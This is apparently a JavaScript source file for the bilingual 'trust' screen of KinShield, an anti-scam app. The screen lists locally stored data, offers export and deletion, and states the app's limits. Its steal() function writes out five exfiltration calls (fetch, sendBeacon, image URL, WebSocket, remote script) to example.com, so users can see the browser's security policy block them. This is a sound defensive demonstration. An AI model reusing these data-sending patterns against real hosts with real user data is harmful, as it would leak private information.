/* "Don't trust us. Check." Every claim here is tested on this phone when you tap, or read from what is really stored. */
(function () {
  const $ = s => document.querySelector(s), H = () => document.documentElement.lang === 'hi', T = (en, hi) => (H() ? hi : en);
  const esc = s => String(s == null ? '' : s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
  const read = (k, d) => { try { return JSON.parse(localStorage.getItem(k)) ?? d; } catch (e) { return d; } };
  let tried = null, saving = '', score = null;

  /* 1. try to send a message out, five different ways, and see who stops it */
  async function steal() {
    const out = 'https://example.com/', got = [], see = e => got.push(e.blockedURI);
    document.addEventListener('securitypolicyviolation', see);
    const load = (tag, set) => new Promise(r => { const el = document.createElement(tag); el.onload = el.onerror = () => { el.remove(); r(); }; set(el); document.head.append(el); setTimeout(r, 800); });
    const ways = [
      [T('Send it to a website', 'किसी वेबसाइट को भेजना'), () => fetch(out + 'a?m=secret', { mode: 'no-cors' })],
      [T('Send it in the background', 'चुपके से भेजना'), () => navigator.sendBeacon(out + 'b', 'secret')],
      [T('Hide it in a picture address', 'तस्वीर के पते में छिपाना'), () => load('img', i => { i.src = out + 'c?m=secret'; })],
      [T('Open a live connection', 'लाइव कनेक्शन खोलना'), () => new Promise(r => { const w = new WebSocket('wss://example.com/d'); w.onerror = w.onopen = r; setTimeout(r, 800); })],
      [T('Load a stranger’s code', 'किसी और का कोड चलाना'), () => load('script', s => { s.src = out + 'e.js'; })]];
    const res = [];
    for (const [name, go] of ways) { const n = got.length; try { await go(); } catch (e) { } await new Promise(r => setTimeout(r, 60)); res.push([name, got.length > n]); }
    document.removeEventListener('securitypolicyviolation', see); return res;
  }

  /* 2. everything this phone keeps for KinShield, in plain words */
  function kept() {
    const log = read('rk.log', []), fm = read('rk.fm', {}), e = fm.elder || {}, heard = read('ks.heard', []), set = read('rk.set', {});
    const rows = [
      [log.length, T('past checks: the result, not the message', 'पुरानी जाँच: नतीजा, मैसेज नहीं')],
      [heard.length, T('UPI IDs a stranger gave you, or scam calls: used to spot a pushed payment, kept a day', 'अजनबी की दी UPI ID या ठगी कॉल: एक दिन रखे जाते हैं')],
      [(e.checker ? 1 : 0) + (fm.protects || []).length, T('family members: name, number and public key', 'परिवार के लोग: नाम, नंबर और सार्वजनिक कुंजी')],
      [(e.known || []).length, T('people you have paid', 'जिन्हें आपने भुगतान किया')],
      [(e.pending || []).length + (fm.decisions || []).length, T('family payment requests and answers', 'परिवार के भुगतान अनुरोध और जवाब')],
      [set.gName || set.gPhone ? 1 : 0, T('family guardian’s name and number', 'परिवार के अभिभावक का नाम और नंबर')],
      [read('ks.alarm', []).length, T('scammers your family watches for', 'ठग जिन पर परिवार की नज़र है')], [(read('ks.record', {}).lines || []).length, T('lines in your sealed record', 'आपके सील किए रिकॉर्ड की पंक्तियाँ')],
      [read('ks.drill', null) ? 1 : 0, T('practice call results', 'अभ्यास कॉल के नतीजे')]];
    return rows.filter(r => r[0]);
  }
  const copy = () => { const o = {}; for (let i = 0; i < localStorage.length; i++) { const k = localStorage.key(i); if (/^(rk|ks)\./.test(k)) o[k] = read(k, localStorage.getItem(k)); } return o; };
  function wipe() { // family protection is left alone, so "tap delete everything" is not a way round it
    const safe = (read('rk.fm', {}).elder || {}).checker;
    if (!confirm(safe ? T('Delete your history and settings? Family protection stays on. To leave it, use Family.', 'इतिहास और सेटिंग मिटाएँ? परिवार की सुरक्षा चालू रहेगी। उसे हटाने के लिए परिवार स्क्रीन पर जाएँ।') : T('Delete everything KinShield keeps on this phone? This can’t be undone.', 'इस फ़ोन पर किनशील्ड का सब कुछ मिटाएँ? यह वापस नहीं आएगा।'))) return;
    Object.keys(localStorage).filter(k => /^(rk|ks)\./.test(k) && !(safe && (k === 'rk.fm' || k === 'ks.alarm'))).forEach(k => localStorage.removeItem(k));
    Object.keys(sessionStorage).filter(k => /^(rk|ks)\./.test(k)).forEach(k => sessionStorage.removeItem(k));
    const done = () => { location.hash = ''; location.reload(); };
    if (safe) return done();
    const q = indexedDB.deleteDatabase('rk-fm'); q.onsuccess = q.onerror = q.onblocked = done;
  }

  const LIMITS = () => {
    const h = score && score.held, s = h && h['scams reported in India'], b = h && h['real bank alerts'];
    return [
      s ? T(`It misses scams. On ${s.n} scam texts reported in India, it found nothing wrong in ${s.safe}, about 1 in ${Math.round(s.n / s.safe)}.`, `यह कुछ ठगी चूक जाता है। भारत में रिपोर्ट हुए ${s.n} ठगी मैसेज में से ${s.safe} में इसे कुछ ग़लत नहीं मिला, यानी लगभग ${Math.round(s.n / s.safe)} में 1।`) : '',
      b ? T(`It raises some false alarms: ${b.n - b.safe} of ${b.n} real bank alerts got a warning.`, `कभी-कभी ग़लत चेतावनी देता है: ${b.n} असली बैंक मैसेज में से ${b.n - b.safe} पर।`) : '',
      T('It only sees what you show it. It does not read your messages or listen to calls on its own.', 'यह वही देखता है जो आप दिखाएँ। यह अपने आप मैसेज नहीं पढ़ता, न कॉल सुनता है।'),
      T('It can’t stop a payment you start in another app. Only a bank that uses KinShield can.', 'किसी दूसरे ऐप से किया भुगतान यह नहीं रोक सकता। सिर्फ़ किनशील्ड इस्तेमाल करने वाला बैंक रोक सकता है।'),
      T('Listening to a call uses your browser’s speech service. In Chrome that normally sends the sound to Google.', 'कॉल सुनने के लिए ब्राउज़र की सेवा लगती है। Chrome में आवाज़ आम तौर पर Google को जाती है।'),
      T('Clearing the browser’s data removes your family protection too.', 'ब्राउज़र का डेटा मिटाने से परिवार की सुरक्षा भी हट जाती है।'),
      T('No outside expert has checked its security yet.', 'किसी बाहरी विशेषज्ञ ने अभी इसकी सुरक्षा नहीं जाँची है।')].filter(Boolean);
  };

  async function draw() {
    const el = $('#trustBox'); if (!el) return;
    const can = !!(window.caches && window.LL && LL.ocr.save), has = can && await LL.ocr.saved(), rows = kept(), ok = tried && tried.filter(x => x[1]).length;
    el.innerHTML = `
      <div class="card pad"><div class="panel-title"><span>${T('Try to steal a message', 'मैसेज चुराने की कोशिश करें')}</span></div>
        <p class="hint">${T('This makes the app try to send a message out in five ways. Your browser should refuse all of them.', 'इससे ऐप पाँच तरीक़ों से मैसेज बाहर भेजने की कोशिश करेगा। आपका ब्राउज़र सबको रोकेगा।')}</p>
        ${tried ? `<h3 class="fm-big" aria-live="polite">${T(`${ok} of ${tried.length} refused`, `${tried.length} में से ${ok} रोके गए`)}</h3>${tried.map(([n, b]) => `<div class="fm-row static"><b>${esc(n)}</b><small>${b ? T('Refused by your browser', 'ब्राउज़र ने रोका') : T('Not refused', 'नहीं रुका')}</small></div>`).join('')}<p class="hint">${T('Links you tap, like WhatsApp or 1930, still open.', 'जो लिंक आप ख़ुद दबाते हैं, जैसे WhatsApp या 1930, वे खुलते हैं।')}</p>` : ''}
        <button class="btn primary" id="trTry">${tried ? T('Try again', 'फिर कोशिश करें') : T('Try to steal it', 'चुराने की कोशिश करें')}</button></div>
      ${can ? `<div class="card pad"><div class="panel-title"><span>${T('Without internet', 'बिना इंटरनेट')}</span></div>
        <p class="hint">${has ? T('Ready. Messages, photos, QR codes and family checks work with no internet. Try it in airplane mode.', 'तैयार। मैसेज, फ़ोटो, QR और परिवार की जाँच बिना इंटरनेट चलती है। एयरप्लेन मोड में आज़माएँ।') : T('Messages, links and QR codes already work. To read photos too, save the photo reader once.', 'मैसेज, लिंक और QR पहले से चलते हैं। फ़ोटो पढ़ने के लिए रीडर एक बार सहेजें।')}</p>
        ${has ? '' : `<button class="btn primary" id="trSave" ${saving ? 'disabled' : ''}>${saving || T('Save photo reader (7 MB)', 'फ़ोटो रीडर सहेजें (7 MB)')}</button>`}</div>` : ''}
      <div class="card pad"><div class="panel-title"><span>${T('What this phone keeps', 'यह फ़ोन क्या रखता है')}</span></div>
        ${rows.length ? rows.map(([n, t]) => `<div class="fm-row static"><b>${n}</b><small style="flex:1">${esc(t)}</small></div>`).join('') : `<p class="hint">${T('Nothing yet.', 'अभी कुछ नहीं।')}</p>`}
        <p class="hint">${T('It is all on this phone. We have no server and no copy.', 'सब इसी फ़ोन पर है। हमारे पास न सर्वर है, न कोई कॉपी।')}</p>
        <div class="row gap wrap"><button class="btn ghost" id="trCopy">${T('Save a copy', 'कॉपी सहेजें')}</button><button class="btn ghost" id="trWipe">${T('Delete it', 'मिटाएँ')}</button></div></div>
      <div class="card pad"><div class="panel-title"><span>${T('What it can’t do', 'यह क्या नहीं कर सकता')}</span></div><ul class="todo">${LIMITS().map(x => `<li>${esc(x)}</li>`).join('')}</ul></div>`;
    $('#trTry').onclick = async e => { e.target.disabled = true; tried = await steal(); draw(); };
    const sv = $('#trSave'); if (sv) sv.onclick = async () => { const show = t => { saving = t; const b = $('#trSave'); if (b) { b.disabled = !!t; b.textContent = t || b.textContent; } }; show(T('Saving…', 'सहेज रहे हैं…')); try { await LL.ocr.save((i, n) => show(T(`Saving ${i} of ${n}`, `${n} में से ${i} सहेजा`))); saving = ''; } catch (e) { saving = ''; draw(); const t = $('#toast'); t.textContent = T('Couldn’t save. Check your internet and storage.', 'सहेजा नहीं जा सका। इंटरनेट और जगह जाँचें।'); t.classList.add('on'); setTimeout(() => t.classList.remove('on'), 4000); return; } draw(); };
    $('#trCopy').onclick = () => { RK.saveFile('kinshield-data.json', 'application/json', JSON.stringify(copy(), null, 1)); };
    $('#trWipe').onclick = wipe;
  }
  fetch('data/accuracy.json').then(r => r.json()).then(j => { score = j; draw(); }).catch(() => { });
  const open = () => { if (location.hash === '#trust') draw(); };
  addEventListener('hashchange', open);
  document.addEventListener('click', e => { if (e.target.closest('[data-go="trust"]')) setTimeout(draw, 0); });
  $('#langBtn').addEventListener('click', () => setTimeout(draw, 0));
  draw(); window.RKTrust = { steal, kept, draw };
})();
